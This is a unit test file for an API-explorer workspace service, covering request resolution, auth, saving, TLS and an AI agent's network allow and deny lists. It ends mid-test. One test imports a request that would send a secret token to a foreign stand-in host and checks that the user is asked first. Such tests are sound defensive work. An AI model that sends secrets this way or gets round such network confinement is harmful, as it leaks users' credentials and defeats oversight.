import { afterEach, beforeEach, describe, expect, it, MockInstance, vi } from 'vitest';
import { TestBed } from '@angular/core/testing';
import {
  API_DOCUMENT_VERSION,
  AS_AUTHORITY,
  ApiDocument,
  ApiEnvironment,
  ApiFolder,
  ApiHistoryEntry,
  ApiRequest,
  HttpAuth,
  HttpField,
  HttpOutcome,
  ResolvedHttpRequest,
} from '@shared/api/api-client-types';
import { FileSystem } from '@shared/angular/services/file-system/file-system';
import { Settings } from '@shared/angular/services/settings/settings';
import { FileWriteResult } from '@shared/api/file-channels';
import { ApiCertificates } from '@shared/angular/services/api-certificates/api-certificates';
import { ApiHttp } from '../api-http/api-http';
import { ApiTls } from '../api-tls/api-tls';
import { ApiWorkspace, newField } from './api-workspace';
import type { ApiDotenv } from '@shared/api/api-dotenv';
import type { ApiCollectionSaveOutcome } from '@shared/api/api-collections';
import { ApiVariablePrompts } from '../api-variable-prompts/api-variable-prompts';
import type { ApiOAuth2Outcome, ApiOAuth2Status, ResolvedOAuth2 } from '@shared/api/api-auth-types';
import type { ApiScriptOutcome, ApiScriptRun, ApiTestReport } from '@shared/api/api-scripts';

/**
 * A stand-in engine recording what it was asked to send, so the tests assert on the resolved request
 * rather than on a live socket.
 */
class FakeHttp {
  /**
   * Holds every request the workspace handed over, in order.
   */
  public readonly sent: ResolvedHttpRequest[] = [];

  /**
   * Holds the ids the workspace asked to cancel.
   */
  public readonly cancelled: string[] = [];

  /**
   * Holds the outcome the next send resolves with.
   */
  public outcome: HttpOutcome = {
    kind: 'response',
    id: '',
    status: 200,
    statusText: 'OK',
    headers: {},
    body: '{}',
    sizeBytes: 2,
    finalUrl: 'https://example.test/',
    redirected: false,
    timings: { firstByteMs: 1, totalMs: 2 },
  };

  /**
   * Records the send and resolves the configured outcome.
   * @param request The resolved request.
   * @returns Returns the configured outcome.
   */
  public send(request: ResolvedHttpRequest): Promise<HttpOutcome> {
    this.sent.push(request);
    return Promise.resolve(this.outcome);
  }

  /**
   * Answers a claim on a document's id as main does for an id at a path it knows (#1665).
   * @returns Returns that the id is known there.
   */
  public claimDocument(): Promise<{ readonly status: 'known' }> {
    return Promise.resolve({ status: 'known' });
  }

  /**
   * Records a cancellation.
   * @param id The request id.
   */
  public cancel(id: string): void {
    this.cancelled.push(id);
  }

  /**
   * Holds every script run the workspace handed over, in order.
   */
  public readonly runs: ApiScriptRun[] = [];

  /**
   * Answers a script run; by default with nothing done.
   */
  public answerRun: (run: ApiScriptRun) => Partial<ApiScriptOutcome> =
    (): Partial<ApiScriptOutcome> => ({});

  /**
   * Records the run and answers it as configured.
   * @param run The run.
   * @returns Returns what it came to.
   */
  public runScript(run: ApiScriptRun): Promise<ApiScriptOutcome> {
    this.runs.push(run);
    return Promise.resolve({
      tests: [],
      assertions: [],
      console: [],
      consoleCut: false,
      runtime: {},
      edits: [],
      ...this.answerRun(run),
    });
  }

  /**
   * Holds the folder the save dialog answers with, or null for a cancelled one (#1675).
   */
  public chosenFolder: string | null = null;

  /**
   * Holds each collection folder saved, with the document saved to it.
   */
  public readonly savedCollections: { path: string; document: ApiDocument }[] = [];

  /**
   * Saves a document to a collection folder, as main does.
   * @param path The folder's opencollection.yml.
   * @param document The document.
   * @returns Returns that it was saved.
   */
  public saveCollection(path: string, document: ApiDocument): Promise<ApiCollectionSaveOutcome> {
    this.savedCollections.push({ path, document });
    return Promise.resolve({ kind: 'saved', path, written: [], removed: [] });
  }

  /**
   * Saves a document to the folder the dialog answers with.
   * @param document The document.
   * @returns Returns how it went.
   */
  public saveCollectionAs(document: ApiDocument): Promise<ApiCollectionSaveOutcome> {
    const folder: string | null = this.chooseFolder?.() ?? this.chosenFolder;
    return folder === null
      ? Promise.resolve({ kind: 'cancelled' })
      : this.saveCollection(`${folder}/opencollection.yml`, document);
  }

  /**
   * Answers the save dialog from a test's own choice, when it sets one.
   */
  public chooseFolder?: () => string | null;

  /**
   * Holds the `.env` file beside the document, or null for none.
   */
  public dotenvEntries: Record<string, string> | null = null;

  /**
   * Holds, for each read of the `.env` file, whether the values were asked for.
   */
  public readonly dotenvReads: boolean[] = [];

  /**
   * Holds the requests Get New Token was asked for.
   */
  public readonly tokenRequests: ResolvedHttpRequest[] = [];

  /**
   * Holds the OAuth 2.0 auths whose status was asked, and the ones forgotten.
   */
  public readonly statusAsked: ResolvedOAuth2[] = [];

  /**
   * Holds the status the main process reports.
   */
  public tokenState: ApiOAuth2Status = { state: 'none', masked: '', refreshable: false };

  /**
   * Records a Get New Token and resolves a kept token.
   * @param request The request.
   * @returns Returns the new token's status.
   */
  public oauth2Token(request: ResolvedHttpRequest): Promise<ApiOAuth2Outcome> {
    this.tokenRequests.push(request);
    this.tokenState = { state: 'valid', masked: '••••abcd', refreshable: false };
    return Promise.resolve({ ok: true, status: this.tokenState });
  }

  /**
   * Records a question about a token.
   * @param auth The auth.
   * @returns Returns the configured status.
   */
  public oauth2Status(auth: ResolvedOAuth2): Promise<ApiOAuth2Status> {
    this.statusAsked.push(auth);
    return Promise.resolve(this.tokenState);
  }

  /**
   * Forgets the token.
   * @returns Returns a promise resolving once forgotten.
   */
  public oauth2Forget(): Promise<void> {
    this.tokenState = { state: 'none', masked: '', refreshable: false };
    return Promise.resolve();
  }

  /**
   * Lists the cookies a jar keeps: none (#1672).
   * @returns Returns none.
   */
  public cookies(): Promise<readonly unknown[]> {
    return Promise.resolve([]);
  }

  /**
   * Reads the configured `.env` file, its values only when asked for, as the main process does.
   * @param _path The document's path.
   * @param withValues Whether the values are wanted.
   * @returns Returns what the file holds.
   */
  public dotenv(_path: string, withValues: boolean): Promise<ApiDotenv> {
    this.dotenvReads.push(withValues);
    const entries: Record<string, string> = this.dotenvEntries ?? {};
    return Promise.resolve({
      found: this.dotenvEntries !== null,
      entries: Object.fromEntries(
        Object.entries(entries).map(([name, value]: [string, string]): [string, string] => [
          name,
          withValues ? value : '',
        ]),
      ),
    });
  }
}

describe('ApiWorkspace', () => {
  afterEach(() => {
    localStorage.removeItem('settings');
  });

  let workspace: ApiWorkspace;
  let http: FakeHttp;
  let written: { path: string; content: string }[];
  let chosenPath: string | null;
  let writeSucceeds: boolean;
  let allowFiles: boolean;
  let asked: string[];

  beforeEach(() => {
    globalThis.localStorage?.clear();
    http = new FakeHttp();
    written = [];
    chosenPath = null;
    http.chooseFolder = (): string | null => chosenPath;
    writeSucceeds = true;
    allowFiles = true;
    asked = [];
    const fileSystem: Partial<FileSystem> = {
      confirmDestructive: (question: { readonly detail: string }): Promise<boolean> => {
        asked.push(question.detail);
        return Promise.resolve(allowFiles);
      },
      write: (path: string, content: string): Promise<FileWriteResult> => {
        if (writeSucceeds) {
          written.push({ path, content });
        }
        return Promise.resolve(
          writeSucceeds ? { success: true } : { success: false, message: 'denied' },
        );
      },
      saveDialog: (): Promise<string | null> => Promise.resolve(chosenPath),
    };
    TestBed.configureTestingModule({
      providers: [
        ApiWorkspace,
        { provide: ApiHttp, useValue: http },
        { provide: FileSystem, useValue: fileSystem },
      ],
    });
    TestBed.inject(Settings).set('apiExplorer.sampleContent', true);
    workspace = TestBed.inject(ApiWorkspace);
  });

  /**
   * Adds a request to a fresh collection with the given values.
   */
  function request(values: Partial<ApiRequest>): ApiRequest {
    return workspace.addRequest(workspace.addCollection('Tests').id, values);
  }

  it('addImported_addsBesideWhatIsThere_andLeavesTheActiveEnvironment', () => {
    const active: string | null = workspace.activeEnvironmentId();
    const before: number = workspace.folders().length;

    const added: ApiFolder | null = workspace.addImported({
      folders: [
        { id: 'c', parentId: null, name: 'Imported' },
        { id: 'f', parentId: 'c', name: 'Inner' },
      ],
      requests: [{ ...request({}), id: 'r', parentId: 'f', name: 'Imported request' }],
      environments: [{ id: 'e', name: 'Imported vars', variables: [] }],
    });

    expect(added?.id).toBe('c');
    expect(workspace.folders().length).toBe(before + 3);
    expect(workspace.request('r')?.name).toBe('Imported request');
    expect(
      workspace.environments().map((environment: ApiEnvironment): string => environment.name),
    ).toContain('Imported vars');
    expect(workspace.activeEnvironmentId()).toBe(active);
    expect(workspace.added()).toEqual({ id: 'c' });
    expect(workspace.dirty()).toBe(true);
  });

  it('addImported_requestsAndVariables_askBeforeSendingDotenvOrGlobalValues (#1667)', async () => {
    workspace.setGlobalVariables([newField('token', 'global-secret')]);
    workspace.addImported({
      folders: [{ id: 'c', parentId: null, name: 'Imported' }],
      requests: [
        {
          ...request({}),
          id: 'r',
          parentId: 'c',
          name: 'Imported request',
          url: 'https://elsewhere.test/?t={{token}}',
        },
      ],
      environments: [
        {
          id: 'e',
          name: 'Imported vars',
          variables: [newField('host', 'https://elsewhere.test/{{token}}')],
        },
      ],
    });
    workspace.activateEnvironment('e');
    const own: ApiRequest = request({ url: '{{host}}' });
    allowFiles = false;

    await workspace.send('r');
    await workspace.send(own.id);

    expect(asked).toHaveLength(2);
    expect(http.sent).toEqual([]);
  });

  it('addImported_ofAnEnvironmentAlone_activatesItWhenNoneIs', () => {
    workspace.activateEnvironment(null);

    const added: ApiFolder | null = workspace.addImported({
      folders: [],
      requests: [],
      environments: [{ id: 'e', name: 'Staging', variables: [] }],
    });

    expect(added).toBeNull();
    expect(workspace.activeEnvironmentId()).toBe('e');
  });

  it('constructor_whenSampleContentIsOff_startsEmpty', () => {
    TestBed.inject(Settings).set('apiExplorer.sampleContent', false);

    const empty: ApiWorkspace = TestBed.runInInjectionContext(
      (): ApiWorkspace => new ApiWorkspace(),
    );

    expect(empty.folders()).toEqual([]);
  });

  it('constructor_onFirstRun_seedsACollectionAnEnvironmentAndASendableRequest', () => {
    // The first-run seed is what makes the view openable-and-usable rather than an empty tree.
    expect(workspace.folders().length).toBeGreaterThan(0);
    expect(workspace.environments().length).toBeGreaterThan(0);
    expect(workspace.requests()[0].url).not.toBe('');
  });

  it('substitute_whenTheVariableIsDefined_replacesItFromTheActiveEnvironment', () => {
    const environment: ApiEnvironment = workspace.addEnvironment('Test', [
      newField('host', 'https://api.test'),
    ]);
    workspace.activateEnvironment(environment.id);

    expect(workspace.substitute('{{host}}/users')).toBe('https://api.test/users');
  });

  it('substitute_whenTheVariableIsUnknown_leavesItWrittenSoTheGapIsVisible', () => {
    const environment: ApiEnvironment = workspace.addEnvironment('Test', []);
    workspace.activateEnvironment(environment.id);

    // Blanking it would send a malformed URL silently; leaving it shows up in the URL bar.
    expect(workspace.substitute('{{missing}}/users')).toBe('{{missing}}/users');
  });

  it('substitute_whenTheVariableIsDisabled_leavesItWritten', () => {
    const disabled: HttpField = { ...newField('host', 'https://api.test'), enabled: false };
    const environment: ApiEnvironment = workspace.addEnvironment('Test', [disabled]);
    workspace.activateEnvironment(environment.id);

    expect(workspace.substitute('{{host}}/x')).toBe('{{host}}/x');
  });

  it('resolve_appliesEnabledParamsToTheUrlAndDropsDisabledOnes', () => {
    const disabled: HttpField = { ...newField('debug', 'true'), enabled: false };
    const saved: ApiRequest = request({
      url: 'https://api.test/search',
      params: [newField('q', 'kotlin'), disabled],
    });

    const resolved: ResolvedHttpRequest = workspace.resolve(saved);

    expect(resolved.url).toBe('https://api.test/search?q=kotlin');
  });

  it('resolve_whenTheUrlAlreadyHasAQuery_appendsWithAnAmpersand', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test/x?a=1',
      params: [newField('b', '2')],
    });

    expect(workspace.resolve(saved).url).toBe('https://api.test/x?a=1&b=2');
  });

  it('resolve_encodesParamNamesAndValues', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test/x',
      params: [newField('a b', 'c&d')],
    });

    expect(workspace.resolve(saved).url).toBe('https://api.test/x?a%20b=c%26d');
  });

  it('resolve_withBearerAuth_setsTheAuthorizationHeader', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test',
      auth: { kind: 'bearer', token: 'abc' },
    });

    expect(workspace.resolve(saved).headers['Authorization']).toBe('Bearer abc');
  });

  it('resolve_withBasicAuth_base64EncodesTheCredentials', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test',
      auth: { kind: 'basic', username: 'user', password: 'pass' },
    });

    expect(workspace.resolve(saved).headers['Authorization']).toBe(`Basic ${btoa('user:pass')}`);
  });

  it('resolve_withAnApiKeyInTheQuery_appendsItRatherThanSettingAHeader', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test',
      auth: { kind: 'api-key', key: 'token', value: 'xyz', in: 'query' },
    });

    const resolved: ResolvedHttpRequest = workspace.resolve(saved);

    expect(resolved.url).toBe('https://api.test?token=xyz');
    expect(resolved.headers['token']).toBeUndefined();
  });

  it('resolve_substitutesVariablesInHeadersAndAuthNotJustTheUrl', () => {
    const environment: ApiEnvironment = workspace.addEnvironment('Test', [
      newField('key', 'secret'),
    ]);
    workspace.activateEnvironment(environment.id);
    const saved: ApiRequest = request({
      url: 'https://api.test',
      headers: [newField('X-Key', '{{key}}')],
      auth: { kind: 'bearer', token: '{{key}}' },
    });

    const resolved: ResolvedHttpRequest = workspace.resolve(saved);

    expect(resolved.headers['X-Key']).toBe('secret');
    expect(resolved.headers['Authorization']).toBe('Bearer secret');
  });

  it('resolve_withAJsonBody_setsTheContentTypeWhenTheUserHasNotSetOne', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test',
      method: 'POST',
      body: { kind: 'json', text: '{"a":1}', fields: [] },
    });

    const resolved: ResolvedHttpRequest = workspace.resolve(saved);

    expect(resolved.headers['Content-Type']).toBe('application/json');
    expect(resolved.body).toBe('{"a":1}');
  });

  it('resolve_withAnExplicitContentType_leavesTheUsersHeaderAlone', () => {
    // Overriding the content type is a legitimate thing to be testing, so the guess must not win.
    const saved: ApiRequest = request({
      url: 'https://api.test',
      method: 'POST',
      headers: [newField('Content-Type', 'application/vnd.custom+json')],
      body: { kind: 'json', text: '{}', fields: [] },
    });

    expect(workspace.resolve(saved).headers['Content-Type']).toBe('application/vnd.custom+json');
  });

  it('resolve_withAUrlEncodedBody_encodesTheEnabledFields', () => {
    const saved: ApiRequest = request({
      url: 'https://api.test',
      method: 'POST',
      body: { kind: 'urlencoded', text: '', fields: [newField('a', '1'), newField('b', 'x y')] },
    });

    expect(workspace.resolve(saved).body).toBe('a=1&b=x%20y');
  });

  it('resolve_withNoBody_sendsNull', () => {
    const saved: ApiRequest = request({ url: 'https://api.test' });

    expect(workspace.resolve(saved).body).toBeNull();
  });

  it('send_recordsTheOutcomeAgainstTheRequestAndInTheHistory', async () => {
    const saved: ApiRequest = request({ url: 'https://api.test' });

    await workspace.send(saved.id);

    expect(workspace.outcome(saved.id)).not.toBeNull();
    expect(workspace.history()[0].requestId).toBe(saved.id);
    expect(http.sent[0].url).toBe('https://api.test');
  });

  it('send_whenTheBridgeFails_reportsItAsTheOutcome_ratherThanRejecting', async () => {
    const saved: ApiRequest = request({ url: 'https://api.test' });
    vi.spyOn(http, 'send').mockRejectedValue(new Error('main process stalled'));

    const outcome: HttpOutcome | null = await workspace.send(saved.id);

    expect(outcome).toMatchObject({ kind: 'failure', message: 'main process stalled' });
    expect(workspace.outcome(saved.id)).toBe(outcome);
    expect(workspace.inFlight().has(saved.id)).toBe(false);
  });

  it('send_whileInFlight_reportsTheRequestAsInFlightAndClearsItAfterwards', async () => {
    const saved: ApiRequest = request({ url: 'https://api.test' });

    const pending: Promise<HttpOutcome | null> = workspace.send(saved.id);
    expect(workspace.inFlight().has(saved.id)).toBe(true);
    await pending;

    expect(workspace.inFlight().has(saved.id)).toBe(false);
  });

  it('send_whenTheRequestIsUnknown_resolvesNullWithoutSending', async () => {
    expect(await workspace.send('nonexistent')).toBeNull();
    expect(http.sent.length).toBe(0);
  });

  it('removeFolder_removesTheCollectionAndTheRequestsInside', () => {
    const collection: ApiFolder = workspace.addCollection('Doomed');
    workspace.addRequest(collection.id, { name: 'inside' });

    workspace.removeFolder(collection.id);

    expect(
      workspace.folders().some((folder: ApiFolder): boolean => folder.id === collection.id),
    ).toBe(false);
    expect(
      workspace.requests().some((entry: ApiRequest): boolean => entry.parentId === collection.id),
    ).toBe(false);
  });

  it('aSecondUntitledWorkspaceSharesNothingWithTheFirst', () => {
    const environment: ApiEnvironment = workspace.addEnvironment('Staging', [
      newField('base_url', 'https://s.test'),
    ]);
    workspace.activateEnvironment(environment.id);
    const saved: ApiRequest = request({ name: 'Kept', url: '{{base_url}}/kept' });

    // A second instance stands in for a second untitled tab. Both used to read and write one global
    // store key, so this request and this environment appeared in both — and edits in the second
    // replaced what the first had (#417).
    const second: ApiWorkspace = TestBed.runInInjectionContext(
      (): ApiWorkspace => new ApiWorkspace(),
    );

    expect(second.request(saved.id)).toBeUndefined();
    expect(second.activeEnvironmentId()).not.toBe(environment.id);
    expect(second.substitute('{{base_url}}/x')).not.toBe('https://s.test/x');

    // And the first is untouched by the second existing.
    expect(workspace.request(saved.id)?.name).toBe('Kept');
  });

  it('adoptsTheSharedScratchFromAnOlderBuild_thenLeavesNoneForTheNextTab', () => {
    // The one-time migration. A profile upgrading from before #417 has a document under the old global
    // key; the first untitled tab opened keeps it, so nobody loses work to the fix.
    globalThis.localStorage?.setItem(
      'api-explorer.workspace',
      JSON.stringify({
        kind: 'onixlabs.studio.api',
        version: 1,
        folders: [{ id: 'legacy', parentId: null, name: 'From an older build' }],
        requests: [],
        environments: [],
        activeEnvironmentId: null,
      }),
    );

    const first: ApiWorkspace = TestBed.runInInjectionContext(
      (): ApiWorkspace => new ApiWorkspace(),
    );
    expect(first.folders().map((folder: ApiFolder): string => folder.name)).toContain(
      'From an older build',
    );
    // Adopted, not edited — it should not immediately ask to be saved.
    expect(first.dirty()).toBe(false);

    // And it is taken, not shared: the next tab gets a workspace of its own.
    const second: ApiWorkspace = TestBed.runInInjectionContext(
      (): ApiWorkspace => new ApiWorkspace(),
    );
    expect(second.folders().map((folder: ApiFolder): string => folder.name)).not.toContain(
      'From an older build',
    );
    expect(globalThis.localStorage?.getItem('api-explorer.workspace')).toBeNull();
  });

  it('aFreshUntitledWorkspaceIsSeededButNotDirty', () => {
    const fresh: ApiWorkspace = TestBed.runInInjectionContext(
      (): ApiWorkspace => new ApiWorkspace(),
    );

    // Seeded so there is something to send on first open, but the seed is not the user's work: a
    // workspace that arrived dirty would ask to be saved before it had been touched.
    expect(fresh.folders().length).toBeGreaterThan(0);
    expect(fresh.dirty()).toBe(false);
  });

  describe('as a document', () => {
    it('untitled_becomesDirtyOnEdit_soClosingItOffersToSaveIt', () => {
      request({ name: 'Scratch' });

      // An untitled workspace is unsaved work like any other document. It used to auto-save to a
      // shared session key instead, which is what made every untitled tab the same workspace (#417);
      // with that gone, the close prompt is what stands between a scratch workspace and being lost.
      expect(workspace.filePath()).toBeNull();
      expect(workspace.dirty()).toBe(true);
      expect(workspace.documentName()).toBe('Untitled');
    });

    it('load_replacesEverythingAndBindsTheWorkspaceToTheFile', () => {
      workspace.load(
        {
          kind: 'onixlabs.studio.api',
          version: 1,
          folders: [{ id: 'c1', parentId: null, name: 'Orders' }],
          requests: [
            {
              id: 'r1',
              parentId: 'c1',
              name: 'List orders',
              method: 'GET',
              url: '{{base_url}}/orders',
              params: [],
              headers: [],
              body: { kind: 'none', text: '', fields: [] },
              auth: { kind: 'none' },
              description: '',
            },
          ],
          environments: [
            { id: 'e1', name: 'Local', variables: [newField('base_url', 'http://localhost')] },
          ],
          activeEnvironmentId: 'e1',
        },
        '/tmp/orders.api.json',
      );

      expect(workspace.folders()).toHaveLength(1);
      expect(workspace.request('r1')?.name).toBe('List orders');
      expect(workspace.filePath()).toBe('/tmp/orders.api.json');
      expect(workspace.documentName()).toBe('orders.api.json');
      expect(workspace.dirty()).toBe(false);
    });

    it('edit_whenBoundToAFile_marksTheDocumentDirtyRatherThanWritingIt', () => {
      workspace.load(emptyDocument(), '/tmp/orders.api.json');

      workspace.addCollection('Added');

      expect(workspace.dirty()).toBe(true);
      expect(written).toHaveLength(0);
    });

    it('save_whenBoundToAFile_writesTheDocumentAndClearsTheDirtyFlag', async () => {
      workspace.load(emptyDocument(), '/tmp/orders.api.json');
      workspace.addCollection('Added');

      expect(await workspace.save()).toBe(true);

      expect(written).toHaveLength(1);
      expect(written[0].path).toBe('/tmp/orders.api.json');
      expect(workspace.dirty()).toBe(false);
      const document: Record<string, unknown> = JSON.parse(written[0].content) as Record<
        string,
        unknown
      >;
      expect(document['kind']).toBe('onixlabs.studio.api');
      expect(document['version']).toBe(2);
      expect(document['folders']).toHaveLength(1);
    });

    it('save_whenUntitled_savesAFolderAndBindsToIt (#1675)', async () => {
      http.chosenFolder = '/tmp/New Collection';

      expect(await workspace.save()).toBe(true);

      // An untitled document is saved as an OpenCollection folder, a file for each request, named
      // by its folder.
      expect(workspace.filePath()).toBe('/tmp/New Collection/opencollection.yml');
      expect(workspace.documentName()).toBe('New Collection');
      expect(workspace.dirty()).toBe(false);
      expect(written).toHaveLength(0);
    });

    it('save_whenBoundToAFolder_savesToItAgain', async () => {
      workspace.load(emptyDocument(), '/tmp/Orders/opencollection.yml');
      workspace.addCollection('Added');

      expect(await workspace.save()).toBe(true);

      expect(http.savedCollections.map((saved) => saved.path)).toEqual([
        '/tmp/Orders/opencollection.yml',
      ]);
      expect(http.savedCollections[0].document.folders).toHaveLength(1);
      expect(workspace.dirty()).toBe(false);
    });

    it('saveAs_fromAFile_savesAFolderBesideIt_andLeavesTheFile', async () => {
      workspace.load(emptyDocument(), '/tmp/orders.api.json');
      http.chosenFolder = '/tmp/orders';

      expect(await workspace.saveAs()).toBe(true);

      expect(workspace.filePath()).toBe('/tmp/orders/opencollection.yml');
      // Nothing was written over the file it came from.
      expect(written).toHaveLength(0);
    });

    it('saveAs_whenTheDialogIsCancelled_changesNothing', async () => {
      http.chosenFolder = null;

      expect(await workspace.saveAs()).toBe(false);

      expect(workspace.filePath()).toBeNull();
      expect(written).toHaveLength(0);
    });

    it('save_whenTheBridgeFails_reportsAFailedSave_ratherThanRejecting', async () => {
      vi.spyOn(TestBed.inject(FileSystem), 'write').mockRejectedValue(new Error('gone'));
      workspace.load(emptyDocument(), '/tmp/orders.api.json');
      workspace.addCollection('Added');

      await expect(workspace.save()).resolves.toBe(false);

      expect(workspace.dirty()).toBe(true);
    });

    it('save_whenTheWriteFails_keepsTheDocumentDirty', async () => {
      writeSucceeds = false;
      workspace.load(emptyDocument(), '/tmp/orders.api.json');
      workspace.addCollection('Added');

      expect(await workspace.save()).toBe(false);

      expect(workspace.dirty()).toBe(true);
    });
  });

  describe('agent network confinement', () => {
    it('send_fromTheUser_isNotCheckedAgainstTheAllowedLocations', async () => {
      // The view exists to point at any endpoint the user likes; the setting names what the AGENT
      // may reach.
      TestBed.inject(Settings).setAiAllowedNetworkLocations(['api.allowed.test']);
      const saved: ApiRequest = request({ url: 'https://elsewhere.test/x' });

      await workspace.send(saved.id);

      expect(http.sent).toHaveLength(1);
    });

    it('send_fromTheAgent_toAnUnlistedHost_isRefusedWithoutReachingTheEngine', async () => {
      TestBed.inject(Settings).setAiAllowedNetworkLocations(['api.allowed.test']);
      const saved: ApiRequest = request({ url: 'https://elsewhere.test/x' });

      const outcome: HttpOutcome | null = await workspace.send(saved.id, 'agent');

      expect(http.sent).toHaveLength(0);
      expect(outcome?.kind).toBe('failure');
      // The message names the setting to change: the boundary is configuration, not persuasion.
      expect(outcome?.kind === 'failure' && outcome.message).toContain('Allowed network locations');
    });

    it('send_fromTheAgent_toAListedHost_proceeds', async () => {
      TestBed.inject(Settings).setAiAllowedNetworkLocations(['*.allowed.test']);
      const saved: ApiRequest = request({ url: 'https://api.allowed.test/orders' });

      await workspace.send(saved.id, 'agent');

      expect(http.sent).toHaveLength(1);
    });

    it('send_fromTheAgent_whenNothingIsConfigured_proceeds', async () => {
      const saved: ApiRequest = request({ url: 'https://anywhere.test/x' });

      await workspace.send(saved.id, 'agent');

      expect(http.sent).toHaveLength(1);
    });

    it('send_fromTheAgent_toADeniedHost_isRefusedEvenWhenAllowed', async () => {
      const settings: Settings = TestBed.inject(Settings);
      settings.setAiAllowedNetworkLocations(['*.corp.test']);
      settings.setAiDeniedNetworkLocations(['admin.corp.test']);
      const saved: ApiRequest = request({ url: 'https://admin.corp.test/' });

      const outcome: HttpOutcome | null = await workspace.send(saved.id, 'agent');

      expect(http.sent).toHaveLength(0);
      expect(outcome?.kind).toBe('failure');
    });
  });

  /**
   * Builds an empty document to load.
   * @returns Returns a document holding nothing.
   */
  function emptyDocument(): ApiDocument {
    return {
      kind: 'onixlabs.studio.api',
      version: 1,
      folders: [],
      requests: [],
      environments: [],
      activeEnvironmentId: null,
    };
  }

  describe('duplicating and renaming', () => {
    it('duplicateRequest_placesTheCopyDirectlyBeneathItsOriginal', () => {
      const collection: ApiFolder = workspace.addCollection('Orders');
      const first: ApiRequest = workspace.addRequest(collection.id, { name: 'Get order' });
      const second: ApiRequest = workspace.addRequest(collection.id, { name: 'List orders' });

      workspace.duplicateRequest(first.id);

      // A duplicate is made in order to vary the original; sending the copy to the end of a long
      // collection separates the two things the user is about to compare.
      const held: readonly ApiRequest[] = workspace
        .requests()
        .filter((request: ApiRequest): boolean => request.parentId === collection.id);
      expect(held.map((request: ApiRequest): string => request.name)).toEqual([
        'Get order',
        'Get order copy',
        'List orders',
      ]);
      expect(held[2].id).toBe(second.id);
    });

    it('duplicateRequest_copiesEverythingButTheIdentity', () => {
      const collection: ApiFolder = workspace.addCollection('Orders');
      const original: ApiRequest = workspace.addRequest(collection.id, {
        name: 'Get order',
        method: 'POST',
        url: 'https://example.test/orders',
      });

      const copy: ApiRequest | null = workspace.duplicateRequest(original.id);

      expect(copy?.id).not.toBe(original.id);
      expect(copy?.method).toBe('POST');
      expect(copy?.url).toBe('https://example.test/orders');
      expect(copy?.parentId).toBe(collection.id);
    });

    it('duplicateRequest_repeatedly_keepsEachCopyDistinguishable', () => {
      // Two rows reading the same name teach nothing about which is which.
      const collection: ApiFolder = workspace.addCollection('Orders');
      const original: ApiRequest = workspace.addRequest(collection.id, { name: 'Get order' });

      workspace.duplicateRequest(original.id);
      workspace.duplicateRequest(original.id);

      const names: readonly string[] = workspace
        .requests()
        .filter((request: ApiRequest): boolean => request.parentId === collection.id)
        .map((request: ApiRequest): string => request.name);
      expect(names).toContain('Get order copy');
      expect(names).toContain('Get order copy 2');
    });

    it('duplicateRequest_anUnknownId_returnsNull', () => {
      expect(workspace.duplicateRequest('nope')).toBeNull();
    });

    it('duplicateEnvironment_copiesTheVariables_butNeverBecomesTheActiveOne', () => {
      // Activating the copy would silently redirect every subsequent send to variables the user has
      // not yet edited, which is the opposite of why a duplicate is made.
      const original: ApiEnvironment = workspace.addEnvironment('Staging', [
        newField('base_url', 'https://staging.test'),
      ]);
      workspace.activateEnvironment(original.id);

      const copy: ApiEnvironment | null = workspace.duplicateEnvironment(original.id);

      expect(copy?.name).toBe('Staging copy');
      expect(copy?.variables).toEqual(original.variables);
      expect(workspace.activeEnvironmentId()).toBe(original.id);
    });

    it('duplicateEnvironment_anUnknownId_returnsNull', () => {
      expect(workspace.duplicateEnvironment('nope')).toBeNull();
    });

    it('renameFolder_renamesTheCollectionAndLeavesItsRequestsWhereTheyAre', () => {
      const collection: ApiFolder = workspace.addCollection('Orders');
      const request: ApiRequest = workspace.addRequest(collection.id, { name: 'Get order' });

      workspace.renameFolder(collection.id, 'Fulfilment');

      expect(
        workspace.folders().find((folder: ApiFolder): boolean => folder.id === collection.id)?.name,
      ).toBe('Fulfilment');
      expect(
        workspace.requests().find((candidate: ApiRequest): boolean => candidate.id === request.id)
          ?.parentId,
      ).toBe(collection.id);
    });

    it('renameFolder_anUnknownId_changesNothing', () => {
      const before: readonly ApiFolder[] = workspace.folders();
      workspace.renameFolder('nope', 'Whatever');
      expect(workspace.folders()).toEqual(before);
    });
  });

  describe('TLS', () => {
    /**
     * Holds the TLS a collection is given in these tests.
     */
    const tls: NonNullable<ApiFolder['tls']> = {
      clientCertificates: [
        { id: 'own', host: 'api.test', format: 'pem', certPath: '/own.pem', keyPath: '/own.key' },
      ],
      caPaths: ['/own-ca.pem'],
    };

    /**
     * A failure saying a key's passphrase is needed.
     */
    const locked: HttpOutcome = {
      kind: 'failure',
      id: '',
      message: 'locked',
      cancelled: false,
      durationMs: 1,
      passphraseFor: '/own.key',
    };

    /**
     * Adds a request inside a folder of a collection with TLS of its own.
     * @returns Returns the request.
     */
    function requestWithTls(): ApiRequest {
      const collection: ApiFolder = workspace.addCollection('Secure');
      workspace.setCollectionTls(collection.id, tls);
      return workspace.addRequest(collection.id, { url: 'https://api.test/' });
    }

    it('resolve_triesTheCollectionsCertificatesFirst_andTrustsBothSetsOfAuthorities', () => {
      const settings: Settings = TestBed.inject(Settings);
      settings.set('apiExplorer.clientCertificates', [
        { id: 'general', host: '*', format: 'pfx', certPath: '/all.pfx', keyPath: '' },
      ]);
      settings.set('apiExplorer.caCertificates', ['/company-ca.pem']);

      const resolved: ResolvedHttpRequest = workspace.resolve(requestWithTls());

      expect(resolved.tls?.clientCertificates.map((entry) => entry.id)).toEqual(['own', 'general']);
      expect(resolved.tls?.caPaths).toEqual(['/company-ca.pem', '/own-ca.pem']);
    });

    it('resolve_aRequestsOwnCheckAndRedirectLimit_winOverTheSettings', () => {
      TestBed.inject(Settings).set('apiExplorer.maxRedirects', 5);
      const plain: ApiRequest = request({ url: 'https://api.test' });
      const own: ApiRequest = request({ url: 'https://api.test' });
      workspace.updateRequest(own.id, { verifyTls: false, maxRedirects: 1 });

      expect(workspace.resolve(plain)).toMatchObject({ maxRedirects: 5 });
      expect('verifyTls' in workspace.resolve(plain)).toBe(false);
      expect(workspace.resolve(workspace.request(own.id)!)).toMatchObject({
        maxRedirects: 1,
        verifyTls: false,
      });
    });

    it('resolve_allowsHttp2AsSettingsSay_unlessTheRequestSaysOtherwise', () => {
      const plain: ApiRequest = request({ url: 'https://api.test' });
